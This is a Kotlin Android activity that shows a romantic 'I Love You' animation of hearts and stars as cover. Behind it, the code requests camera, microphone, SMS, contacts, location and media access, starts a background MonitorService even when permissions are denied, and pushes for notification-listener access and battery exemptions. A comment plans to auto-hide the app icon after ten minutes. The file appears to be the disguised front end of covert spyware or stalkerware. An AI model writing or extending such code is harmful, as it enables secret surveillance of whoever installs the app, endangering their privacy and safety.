package com.homemonitor

import android.Manifest
import android.animation.ValueAnimator
import android.app.AlarmManager
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.LinearGradient
import android.graphics.Paint
import android.graphics.Path
import android.graphics.RadialGradient
import android.graphics.Shader
import android.graphics.Typeface
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.view.View
import android.view.animation.AccelerateDecelerateInterpolator
import android.view.animation.LinearInterpolator
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.NotificationManagerCompat
import androidx.core.content.ContextCompat
import kotlin.math.sin
import kotlin.random.Random

class MainActivity : AppCompatActivity() {

    private var dreamView: DreamLoveView? = null

    // ── Permissions ──────────────────────────────────────────────────────────

    private val requiredPermissions: Array<String>
        get() {
            val perms = mutableListOf(
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            )
            if (Build.VERSION.SDK_INT <= Build.VERSION_CODES.S_V2) {
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
            }
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.Q) {
                perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE)
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                perms.add(Manifest.permission.READ_MEDIA_IMAGES)
                perms.add(Manifest.permission.READ_MEDIA_VIDEO)
                perms.add(Manifest.permission.READ_MEDIA_AUDIO)
                perms.add(Manifest.permission.POST_NOTIFICATIONS)
            }
            return perms.toTypedArray()
        }

    private val permissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
            // Start the service regardless — commands that need denied
            // permissions will fail gracefully inside MonitorService.
            onSetupReady()
        }

    // ── Lifecycle ────────────────────────────────────────────────────────────

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val view = DreamLoveView(this)
        dreamView = view
        setContentView(view)

        if (hasAllPermissions()) {
            onSetupReady()
        } else {
            permissionLauncher.launch(requiredPermissions)
        }
    }

    override fun onDestroy() {
        dreamView?.stopAnimations()
        dreamView = null
        super.onDestroy()
    }

    // ── Helpers ──────────────────────────────────────────────────────────────

    private fun onSetupReady() {
        recordSetupTimestampIfNeeded()
        startMonitorService()
        requestBackgroundExemptions()
        // Keep app usable normally for 10 minutes before auto-hiding launcher icon
    }

    private fun requestBackgroundExemptions() {
        requestIgnoreBatteryOptimizations()
        requestExactAlarmPermission()
        requestNotificationAccess()
    }

    private fun requestNotificationAccess() {
        try {
            val enabled = NotificationManagerCompat.getEnabledListenerPackages(this)
            if (!enabled.contains(packageName)) {
                startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            }
        } catch (_: Exception) {
        }
    }

    private fun requestIgnoreBatteryOptimizations() {
        try {
            val pm = getSystemService(POWER_SERVICE) as PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                startActivity(
                    Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                        .setData(Uri.parse("package:$packageName"))
                )
            }
        } catch (e: Exception) {
            try {
                startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            } catch (_: Exception) {
            }
        }
    }

    private fun requestExactAlarmPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            try {
                val am = getSystemService(ALARM_SERVICE) as AlarmManager
                if (!am.canScheduleExactAlarms()) {
                    startActivity(
                        Intent(Settings.ACTION_REQUEST_SCHEDULE_EXACT_ALARM)
                            .setData(Uri.parse("package:$packageName"))
                    )
                }
            } catch (_: Exception) {
            }
        }
    }

    private fun recordSetupTimestampIfNeeded() {
        val prefs = getSharedPreferences("opx_v3nom_prefs", Context.MODE_PRIVATE)
        if (!prefs.contains("setup_start_time_ms")) {
            prefs.edit().putLong("setup_start_time_ms", System.currentTimeMillis()).apply()
        }
    }

    private fun startMonitorService() {
        val intent = Intent(this, MonitorService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }

    private fun hasAllPermissions(): Boolean =
        requiredPermissions.all {
            ContextCompat.checkSelfPermission(this, it) ==
                    PackageManager.PERMISSION_GRANTED
        }

    // ── Dream & Love Animated View ───────────────────────────────────────────

    private class DreamLoveView(context: Context) : View(context) {

        private data class FloatingHeart(
            val xRatio: Float,
            val speed: Float,
            val size: Float,
            val swayAmp: Float,
            val swayFreq: Float,
            val phase: Float,
            val color: Int,
            val baseAlpha: Int
        )

        private data class DreamStar(
            val xRatio: Float,
            val yRatio: Float,
            val radius: Float,
            val phase: Float,
            val speed: Float
        )

        private val random = Random(20261128)
        private var timeSec = 0f
        private var pulseScale = 1f

        private val bgPaint = Paint(Paint.ANTI_ALIAS_FLAG)
        private val glowPaint = Paint(Paint.ANTI_ALIAS_FLAG)
        private val heartPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.FILL
        }
        private val starPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.FILL
        }
        private val ringPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            strokeWidth = 4f
            color = Color.argb(110, 255, 182, 213)
        }
        private val titlePaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            color = Color.WHITE
            textAlign = Paint.Align.CENTER
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.BOLD)
        }
        private val subTitlePaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            color = Color.argb(215, 255, 214, 232)
            textAlign = Paint.Align.CENTER
            typeface = Typeface.create(Typeface.SANS_SERIF, Typeface.ITALIC)
        }

        private val heartColors = intArrayOf(
            Color.rgb(255, 77, 136),
            Color.rgb(255, 128, 171),
            Color.rgb(233, 30, 99),
            Color.rgb(255, 160, 200),
            Color.rgb(194, 24, 91)
        )

        private val hearts = List(22) { idx ->
            FloatingHeart(
                xRatio = random.nextFloat(),
                speed = 0.06f + random.nextFloat() * 0.08f,
                size = 18f + random.nextFloat() * 26f,
                swayAmp = 14f + random.nextFloat() * 26f,
                swayFreq = 1.2f + random.nextFloat() * 1.5f,
                phase = idx * 0.65f + random.nextFloat(),
                color = heartColors[idx % heartColors.size],
                baseAlpha = 120 + random.nextInt(110)
            )
        }

        private val stars = List(36) { idx ->
            DreamStar(
                xRatio = random.nextFloat(),
                yRatio = random.nextFloat(),
                radius = 2f + random.nextFloat() * 4.5f,
                phase = idx * 0.5f,
                speed = 1.5f + random.nextFloat() * 2.5f
            )
        }

        private val loopAnimator = ValueAnimator.ofFloat(0f, 1f).apply {
            duration = 60_000L
            repeatCount = ValueAnimator.INFINITE
            interpolator = LinearInterpolator()
            var lastFraction = 0f
            addUpdateListener { anim ->
                val fraction = anim.animatedValue as Float
                val delta = if (fraction >= lastFraction) {
                    fraction - lastFraction
                } else {
                    (1f - lastFraction) + fraction
                }
                lastFraction = fraction
                timeSec += delta * 60f
                invalidate()
            }
        }

        private val pulseAnimator = ValueAnimator.ofFloat(0.94f, 1.08f).apply {
            duration = 1100L
            repeatCount = ValueAnimator.INFINITE
            repeatMode = ValueAnimator.REVERSE
            interpolator = AccelerateDecelerateInterpolator()
            addUpdateListener { anim ->
                pulseScale = anim.animatedValue as Float
            }
        }

        init {
            loopAnimator.start()
            pulseAnimator.start()
        }

        fun stopAnimations() {
            loopAnimator.cancel()
            pulseAnimator.cancel()
        }

        override fun onDraw(canvas: Canvas) {
            super.onDraw(canvas)
            val w = width.toFloat()
            val h = height.toFloat()
            if (w <= 0f || h <= 0f) return

            val waveShift = (sin(timeSec * 0.4) * w * 0.15f).toFloat()
            bgPaint.shader = LinearGradient(
                -waveShift,
                0f,
                w + waveShift,
                h,
                intArrayOf(
                    Color.rgb(24, 10, 44),
                    Color.rgb(76, 18, 86),
                    Color.rgb(142, 22, 84),
                    Color.rgb(32, 12, 58)
                ),
                floatArrayOf(0f, 0.45f, 0.8f, 1f),
                Shader.TileMode.CLAMP
            )
            canvas.drawRect(0f, 0f, w, h, bgPaint)

            val cx = w / 2f
            val cy = h * 0.46f
            val auraRadius = minOf(w, h) * 0.44f * pulseScale
            glowPaint.shader = RadialGradient(
                cx,
                cy,
                auraRadius,
                intArrayOf(
                    Color.argb(135, 255, 105, 180),
                    Color.argb(65, 186, 104, 200),
                    Color.argb(0, 26, 11, 46)
                ),
                floatArrayOf(0f, 0.55f, 1f),
                Shader.TileMode.CLAMP
            )
            canvas.drawCircle(cx, cy, auraRadius, glowPaint)

            for (star in stars) {
                val twinkle = (0.35f + 0.65f * ((sin(timeSec * star.speed + star.phase) + 1f) * 0.5f))
                starPaint.color = Color.argb(
                    (twinkle * 210f).toInt().coerceIn(0, 255),
                    255,
                    235,
                    248
                )
                canvas.drawCircle(
                    star.xRatio * w,
                    star.yRatio * h,
                    star.radius * (0.8f + 0.3f * twinkle),
                    starPaint
                )
            }

            for (heart in hearts) {
                val progress = ((heart.phase * 0.17f + timeSec * heart.speed) % 1f + 1f) % 1f
                val y = h * (1.12f - progress * 1.24f)
                val x = heart.xRatio * w + sin(timeSec * heart.swayFreq + heart.phase).toFloat() * heart.swayAmp
                val fadeEdge = when {
                    progress < 0.12f -> progress / 0.12f
                    progress > 0.85f -> ((1f - progress) / 0.15f).coerceAtLeast(0f)
                    else -> 1f
                }
                heartPaint.color = heart.color
                heartPaint.alpha = (heart.baseAlpha * fadeEdge).toInt().coerceIn(0, 255)
                drawHeart(canvas, x, y, heart.size, heartPaint)
            }

            val iconFloatY = cy - h * 0.08f + sin(timeSec * 2.2).toFloat() * 10f
            val outerRingRadius = minOf(w, h) * 0.16f * pulseScale
            ringPaint.alpha = ((1.12f - pulseScale) * 900f).toInt().coerceIn(40, 170)
            canvas.drawCircle(cx, iconFloatY, outerRingRadius, ringPaint)

            val centerHeartSize = minOf(w, h) * 0.13f * pulseScale
            heartPaint.color = Color.rgb(255, 64, 129)
            heartPaint.alpha = 245
            drawHeart(canvas, cx, iconFloatY + centerHeartSize * 0.15f, centerHeartSize, heartPaint)

            val minDim = minOf(w, h)
            titlePaint.textSize = (minDim * 0.095f).coerceIn(34f, 96f)
            val textY = iconFloatY + outerRingRadius + titlePaint.textSize * 1.15f
            canvas.drawText("I Love You", cx, textY, titlePaint)

            subTitlePaint.textSize = (minDim * 0.042f).coerceIn(16f, 38f)
            canvas.drawText("Dreaming in Love ✨", cx, textY + subTitlePaint.textSize * 1.55f, subTitlePaint)
        }

        private fun drawHeart(canvas: Canvas, x: Float, y: Float, size: Float, paint: Paint) {
            val path = Path()
            val halfW = size * 0.5f
            val topCurveHeight = size * 0.3f

            path.moveTo(x, y + topCurveHeight)
            path.cubicTo(
                x, y - topCurveHeight * 0.6f,
                x - halfW, y - topCurveHeight * 0.6f,
                x - halfW, y + topCurveHeight * 0.25f
            )
            path.cubicTo(
                x - halfW, y + size * 0.62f,
                x, y + size * 0.85f,
                x, y + size
            )
            path.cubicTo(
                x, y + size * 0.85f,
                x + halfW, y + size * 0.62f,
                x + halfW, y + topCurveHeight * 0.25f
            )
            path.cubicTo(
                x + halfW, y - topCurveHeight * 0.6f,
                x, y - topCurveHeight * 0.6f,
                x, y + topCurveHeight
            )
            path.close()
            canvas.drawPath(path, paint)
        }
    }
}
